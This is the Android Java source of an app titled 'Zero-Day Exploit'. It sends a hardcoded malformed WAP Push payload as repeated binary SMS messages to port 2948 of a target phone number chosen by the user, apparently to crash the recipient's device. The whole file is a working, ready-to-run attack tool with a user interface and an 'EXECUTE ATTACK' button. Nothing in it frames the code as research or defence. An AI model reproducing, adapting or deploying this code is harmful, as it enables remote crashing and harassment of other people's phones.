package com.markb.wappushcrash;

import android.Manifest;
import android.app.Activity;
import android.app.PendingIntent;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.pm.PackageManager;
import android.graphics.Color;
import android.graphics.Typeface;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.telephony.SmsManager;
import android.telephony.SubscriptionInfo;
import android.telephony.SubscriptionManager;
import android.text.InputType;
import android.text.SpannableString;
import android.text.Spanned;
import android.text.style.ForegroundColorSpan;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup.LayoutParams;
import android.widget.AdapterView;
import android.widget.ArrayAdapter;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.Spinner;
import android.widget.TextView;

import java.text.SimpleDateFormat;
import java.util.Date;
import java.util.List;
import java.util.Locale;

import com.google.android.material.card.MaterialCardView;

public class MainActivity extends Activity {

    private static final byte[] CRASH_PDU = {
        0x01, 0x06, (byte) 0x88, (byte) 0x80, (byte) 0x80, (byte) 0x80, 0x00, (byte) 0xBE
    };
    
    private static final String SMS_SENT_ACTION = "com.markb.wappushcrash.SMS_SENT";

    private EditText phoneInput;
    private EditText countInput;
    private EditText delayInput;
    private Spinner senderSpinner;
    private TextView statusLog;
    private ScrollView statusScroll;
    private Button sendBtn;
    private List<SubscriptionInfo> subs;
    private Handler handler = new Handler(Looper.getMainLooper());
    
    private int totalPackets = 1;
    private int sentPackets = 0;
    private long currentDelay = 100;
    private String currentTarget = "";
    private int currentSubId = -1;

    private final BroadcastReceiver smsStatusReceiver = new BroadcastReceiver() {
        @Override
        public void onReceive(Context context, Intent intent) {
            if (SMS_SENT_ACTION.equals(intent.getAction())) {
                int resultCode = getResultCode();
                sentPackets++;
                
                if (resultCode == Activity.RESULT_OK) {
                    appendLog("Packet " + sentPackets + "/" + totalPackets + " sent successfully. [ACK RECEIVED]", "success");
                } else {
                    String errorMsg = getSmsError(resultCode);
                    appendLog("Packet " + sentPackets + "/" + totalPackets + " failed. [" + errorMsg + "]", "error");
                }
                
                if (sentPackets >= totalPackets) {
                    appendLog("--------------------------------------------------", "info");
                    appendLog("Attack sequence completed.", "warn");
                    appendLog("Total Packets: " + totalPackets + " | Status: Finished.", "info");
                    unlockUI();
                } else {
                    handler.postDelayed(MainActivity.this::sendNextPacket, currentDelay);
                }
            }
        }
    };

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        getWindow().getDecorView().setBackgroundColor(Color.parseColor("#121212"));
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(smsStatusReceiver, new IntentFilter(SMS_SENT_ACTION), Context.RECEIVER_EXPORTED);
        } else {
            registerReceiver(smsStatusReceiver, new IntentFilter(SMS_SENT_ACTION));
        }

        ScrollView mainScroll = new ScrollView(this);
        mainScroll.setBackgroundColor(Color.parseColor("#121212"));
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(48, 96, 48, 48);
        mainScroll.addView(root, new LayoutParams(LayoutParams.MATCH_PARENT, LayoutParams.WRAP_CONTENT));
        setContentView(mainScroll);

        TextView title = new TextView(this);
        title.setText("Zero-Day Exploit");
        title.setTextColor(Color.parseColor("#FF5555"));
        title.setTextSize(28);
        title.setTypeface(null, Typeface.BOLD);
        title.setGravity(Gravity.CENTER);
        root.addView(title);

        TextView subtitle = new TextView(this);
        subtitle.setText("Developed by @M4lic1ous");
        subtitle.setTextColor(Color.parseColor("#AAAAAA"));
        subtitle.setTextSize(14);
        subtitle.setGravity(Gravity.CENTER);
        subtitle.setPadding(0, 8, 0, 32);
        root.addView(subtitle);

        MaterialCardView card = new MaterialCardView(this);
        LinearLayout.LayoutParams cardParams = new LinearLayout.LayoutParams(
                LayoutParams.MATCH_PARENT, LayoutParams.WRAP_CONTENT);
        cardParams.setMargins(0, 0, 0, 24);
        card.setLayoutParams(cardParams);
        card.setCardBackgroundColor(Color.parseColor("#1E1E1E"));
        card.setRadius(24);
        card.setCardElevation(8);

        LinearLayout cardContent = new LinearLayout(this);
        cardContent.setOrientation(LinearLayout.VERTICAL);
        cardContent.setPadding(32, 32, 32, 32);
        card.addView(cardContent);

        TextView phoneLabel = new TextView(this);
        phoneLabel.setText("Target Phone Number");
        phoneLabel.setTextColor(Color.parseColor("#AAAAAA"));
        phoneLabel.setTextSize(14);
        phoneLabel.setPadding(0, 0, 0, 8);
        cardContent.addView(phoneLabel);

        phoneInput = new EditText(this);
        phoneInput.setHint("e.g. 09123456789");
        phoneInput.setHintTextColor(Color.parseColor("#666666"));
        phoneInput.setInputType(InputType.TYPE_CLASS_PHONE);
        phoneInput.setTextColor(Color.WHITE);
        phoneInput.setBackgroundColor(Color.parseColor("#2A2A2A"));
        phoneInput.setPadding(24, 24, 24, 24);
        cardContent.addView(phoneInput);
        
        View spacer1 = new View(this);
        spacer1.setLayoutParams(new LinearLayout.LayoutParams(LayoutParams.MATCH_PARENT, 24));
        cardContent.addView(spacer1);

        TextView simLabel = new TextView(this);
        simLabel.setText("Send from SIM");
        simLabel.setTextColor(Color.parseColor("#AAAAAA"));
        simLabel.setTextSize(14);
        simLabel.setPadding(0, 0, 0, 8);
        cardContent.addView(simLabel);

        senderSpinner = new Spinner(this);
        senderSpinner.setBackgroundColor(Color.parseColor("#2A2A2A"));
        cardContent.addView(senderSpinner);

        View spacer2 = new View(this);
        spacer2.setLayoutParams(new LinearLayout.LayoutParams(LayoutParams.MATCH_PARENT, 24));
        cardContent.addView(spacer2);

        LinearLayout rowLayout = new LinearLayout(this);
        rowLayout.setOrientation(LinearLayout.HORIZONTAL);

        LinearLayout countCol = new LinearLayout(this);
        countCol.setOrientation(LinearLayout.VERTICAL);
        countCol.setLayoutParams(new LinearLayout.LayoutParams(0, LayoutParams.WRAP_CONTENT, 1f));
        
        TextView countLabel = new TextView(this);
        countLabel.setText("Packet Count");
        countLabel.setTextColor(Color.parseColor("#AAAAAA"));
        countLabel.setTextSize(14);
        countLabel.setPadding(0, 0, 0, 8);
        countCol.addView(countLabel);

        countInput = new EditText(this);
        countInput.setInputType(InputType.TYPE_CLASS_NUMBER);
        countInput.setText("5");
        countInput.setTextColor(Color.WHITE);
        countInput.setBackgroundColor(Color.parseColor("#2A2A2A"));
        countInput.setPadding(24, 24, 24, 24);
        countCol.addView(countInput);
        rowLayout.addView(countCol);

        View spacerMiddle = new View(this);
        spacerMiddle.setLayoutParams(new LinearLayout.LayoutParams(24, LayoutParams.MATCH_PARENT));
        rowLayout.addView(spacerMiddle);

        LinearLayout delayCol = new LinearLayout(this);
        delayCol.setOrientation(LinearLayout.VERTICAL);
        delayCol.setLayoutParams(new LinearLayout.LayoutParams(0, LayoutParams.WRAP_CONTENT, 1f));

        TextView delayLabel = new TextView(this);
        delayLabel.setText("Delay (ms)");
        delayLabel.setTextColor(Color.parseColor("#AAAAAA"));
        delayLabel.setTextSize(14);
        delayLabel.setPadding(0, 0, 0, 8);
        delayCol.addView(delayLabel);

        delayInput = new EditText(this);
        delayInput.setInputType(InputType.TYPE_CLASS_NUMBER);
        delayInput.setText("500");
        delayInput.setTextColor(Color.WHITE);
        delayInput.setBackgroundColor(Color.parseColor("#2A2A2A"));
        delayInput.setPadding(24, 24, 24, 24);
        delayCol.addView(delayInput);

        rowLayout.addView(delayCol);
        cardContent.addView(rowLayout);
        root.addView(card);

        sendBtn = new Button(this);
        sendBtn.setText("EXECUTE ATTACK");
        sendBtn.setTextColor(Color.WHITE);
        sendBtn.setBackgroundColor(Color.parseColor("#FF5555"));
        sendBtn.setPadding(0, 32, 0, 32);
        sendBtn.setTypeface(null, Typeface.BOLD);
        sendBtn.setOnClickListener(v -> startAttack());
        root.addView(sendBtn);
        
        View spacer3 = new View(this);
        spacer3.setLayoutParams(new LinearLayout.LayoutParams(LayoutParams.MATCH_PARENT, 24));
        root.addView(spacer3);

        LinearLayout logHeader = new LinearLayout(this);
        logHeader.setOrientation(LinearLayout.HORIZONTAL);
        logHeader.setBackgroundColor(Color.parseColor("#1A1A1A"));
        logHeader.setPadding(24, 16, 24, 16);
        logHeader.setGravity(Gravity.CENTER_VERTICAL);

        TextView logTitle = new TextView(this);
        logTitle.setText("system.log");
        logTitle.setTextColor(Color.parseColor("#888888"));
        logTitle.setTextSize(12);
        logTitle.setTypeface(Typeface.MONOSPACE);
        logTitle.setLayoutParams(new LinearLayout.LayoutParams(0, LayoutParams.WRAP_CONTENT, 1f));
        logHeader.addView(logTitle);
        
        TextView dots = new TextView(this);
        dots.setText("● ● ●");
        dots.setTextColor(Color.parseColor("#FFAA00"));
        dots.setTextSize(12);
        logHeader.addView(dots);
        root.addView(logHeader);

        statusScroll = new ScrollView(this);
        statusScroll.setBackgroundColor(Color.parseColor("#0A0A0A"));
        statusScroll.setLayoutParams(new LinearLayout.LayoutParams(LayoutParams.MATCH_PARENT, 600));
        
        statusLog = new TextView(this);
        statusLog.setTextColor(Color.parseColor("#AAAAAA"));
        statusLog.setTextSize(12);
        statusLog.setTypeface(Typeface.MONOSPACE);
        statusLog.setPadding(24, 24, 24, 24);
        appendLog("System initialized. Awaiting commands...", "info");
        statusScroll.addView(statusLog);
        root.addView(statusScroll);

        requestPermissions(new String[] {
            Manifest.permission.SEND_SMS,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.READ_PHONE_STATE
        }, 1);

        populateSubsAndAutofill();
    }

    @Override
    protected void onDestroy() {
        super.onDestroy();
        try {
            unregisterReceiver(smsStatusReceiver);
        } catch (Exception ignored) {}
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions, int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        populateSubsAndAutofill();
    }

    private void populateSubsAndAutofill() {
        try {
            SubscriptionManager sm = (SubscriptionManager) getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
            if (sm == null) return;

            if (checkSelfPermission(Manifest.permission.READ_PHONE_STATE) != PackageManager.PERMISSION_GRANTED) {
                appendLog("Grant READ_PHONE_STATE for SIM enumeration.", "warn");
                return;
            }

            subs = sm.getActiveSubscriptionInfoList();
            if (subs == null || subs.isEmpty()) {
                appendLog("No active SIMs found.", "warn");
                return;
            }

            String[] items = new String[subs.size()];
            for (int i = 0; i < subs.size(); i++) {
                SubscriptionInfo s = subs.get(i);
                items[i] = "SIM " + (i + 1) + " — " + s.getDisplayName() + " (slot " + s.getSimSlotIndex() + ")";
            }
            ArrayAdapter<String> adapter = new ArrayAdapter<>(this, android.R.layout.simple_spinner_item, items);
            adapter.setDropDownViewResource(android.R.layout.simple_spinner_dropdown_item);
            senderSpinner.setAdapter(adapter);

            senderSpinner.setOnItemSelectedListener(new AdapterView.OnItemSelectedListener() {
                @Override
                public void onItemSelected(AdapterView<?> parent, View view, int position, long id) {
                    autofillDestForSender(position);
                }
                @Override
                public void onNothingSelected(AdapterView<?> parent) {}
            });

            autofillDestForSender(senderSpinner.getSelectedItemPosition());
        } catch (Exception e) {
            appendLog("Auto-fill error: " + e.getMessage(), "error");
        }
    }

    private String resolveNumber(SubscriptionInfo s) {
        if (s == null) return null;
        SubscriptionManager sm = (SubscriptionManager) getSystemService(Context.TELEPHONY_SUBSCRIPTION_SERVICE);
        int subId = s.getSubscriptionId();
        
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            try {
                String n = sm.getPhoneNumber(subId);
                if (n != null && !n.isEmpty()) return n;
            } catch (Exception ignored) {}
            try {
                String n = sm.getPhoneNumber(subId, SubscriptionManager.PHONE_NUMBER_SOURCE_IMS);
                if (n != null && !n.isEmpty()) return n;
            } catch (Exception ignored) {}
            try {
                String n = sm.getPhoneNumber(subId, SubscriptionManager.PHONE_NUMBER_SOURCE_CARRIER);
                if (n != null && !n.isEmpty()) return n;
            } catch (Exception ignored) {}
            try {
                String n = sm.getPhoneNumber(subId, SubscriptionManager.PHONE_NUMBER_SOURCE_UICC);
                if (n != null && !n.isEmpty()) return n;
            } catch (Exception ignored) {}
        }
        
        String n = s.getNumber();
        if (n != null && !n.isEmpty()) return n;
        return null;
    }

    private void autofillDestForSender(int senderPos) {
        if (subs == null || subs.isEmpty()) return;
        if (senderPos < 0 || senderPos >= subs.size()) senderPos = 0;
        String autoNum = null;
        int chosenIdx = -1;
        for (int i = 0; i < subs.size(); i++) {
            if (i == senderPos) continue;
            String n = resolveNumber(subs.get(i));
            if (n != null && !n.isEmpty()) {
                autoNum = n;
                chosenIdx = i;
                break;
            }
        }
        if (autoNum == null && !subs.isEmpty()) {
            String n = resolveNumber(subs.get(senderPos));
            if (n != null && !n.isEmpty()) {
                autoNum = n;
                chosenIdx = senderPos;
            }
        }
        if (autoNum != null) {
            phoneInput.setText(autoNum);
            appendLog("Auto-filled from SIM " + (chosenIdx + 1) + ": " + autoNum, "info");
        } else {
            appendLog("No MSISDN available on any SIM. Enter manually.", "warn");
        }
    }

    private void appendLog(String message, String type) {
        String time = new SimpleDateFormat("HH:mm:ss", Locale.US).format(new Date());
        String prefix = "[" + time + "] ";
        
        int color = Color.parseColor("#AAAAAA");
        if (type.equals("error")) color = Color.parseColor("#FF5555");
        else if (type.equals("success")) color = Color.parseColor("#00FF55");
        else if (type.equals("warn")) color = Color.parseColor("#FFAA00");
        
        SpannableString spannable = new SpannableString(prefix + message + "\n");
        spannable.setSpan(new ForegroundColorSpan(color), 0, spannable.length(), Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
        
        statusLog.append(spannable);
        statusScroll.post(() -> statusScroll.fullScroll(View.FOCUS_DOWN));
    }

    private void unlockUI() {
        handler.post(() -> {
            sendBtn.setEnabled(true);
            sendBtn.setText("EXECUTE ATTACK");
            sendBtn.setBackgroundColor(Color.parseColor("#FF5555"));
        });
    }

    private String getSmsError(int resultCode) {
        switch (resultCode) {
            case SmsManager.RESULT_ERROR_GENERIC_FAILURE: return "GENERIC_FAILURE";
            case SmsManager.RESULT_ERROR_NO_SERVICE: return "NO_SERVICE";
            case SmsManager.RESULT_ERROR_NULL_PDU: return "NULL_PDU";
            case SmsManager.RESULT_ERROR_RADIO_OFF: return "RADIO_OFF";
            default: return "UNKNOWN_ERROR";
        }
    }

    private void startAttack() {
        String dest = phoneInput.getText() != null ? phoneInput.getText().toString().trim() : "";
        if (dest.isEmpty()) {
            appendLog("Error: Target phone number is required.", "error");
            return;
        }
        if (checkSelfPermission(Manifest.permission.SEND_SMS) != PackageManager.PERMISSION_GRANTED) {
            appendLog("Error: SEND_SMS not granted.", "error");
            return;
        }
        if (subs == null || subs.isEmpty()) {
            appendLog("Error: No SIM info available.", "error");
            return;
        }

        try {
            totalPackets = Integer.parseInt(countInput.getText().toString());
            currentDelay = Long.parseLong(delayInput.getText().toString());
        } catch (Exception e) {
            totalPackets = 1;
            currentDelay = 100;
        }
        
        if (totalPackets < 1) totalPackets = 1;
        if (currentDelay < 0) currentDelay = 0;

        int pos = senderSpinner.getSelectedItemPosition();
        if (pos < 0 || pos >= subs.size()) pos = 0;
        currentSubId = subs.get(pos).getSubscriptionId();
        currentTarget = dest;
        sentPackets = 0;

        sendBtn.setEnabled(false);
        sendBtn.setText("ATTACK IN PROGRESS...");
        sendBtn.setBackgroundColor(Color.parseColor("#553333"));
        
        statusLog.setText("");
        appendLog("Initializing attack sequence...", "warn");
        appendLog("Target: " + currentTarget, "info");
        appendLog("Source: SIM " + (pos + 1), "info");
        appendLog("Payload: 01 06 88 80 80 80 00 BE (Port 2948)", "info");
        appendLog("Packet Count: " + totalPackets + " | Delay: " + currentDelay + "ms", "info");
        appendLog("--------------------------------------------------", "info");

        handler.postDelayed(this::sendNextPacket, 500);
    }

    private void sendNextPacket() {
        try {
            SmsManager mgr;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.S) {
                mgr = getSystemService(SmsManager.class).createForSubscriptionId(currentSubId);
            } else {
                mgr = SmsManager.getDefault();
            }
            
            Intent sentIntent = new Intent(SMS_SENT_ACTION);
            sentIntent.setPackage(getPackageName());
            
            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                flags |= PendingIntent.FLAG_IMMUTABLE;
            }
            
            PendingIntent sentPI = PendingIntent.getBroadcast(this, 0, sentIntent, flags);
            
            mgr.sendDataMessage(currentTarget, null, (short) 2948, CRASH_PDU, sentPI, null);
        } catch (Exception e) {
            appendLog("Error at packet " + (sentPackets + 1) + ": " + e.getMessage(), "error");
            unlockUI();
        }
    }
}
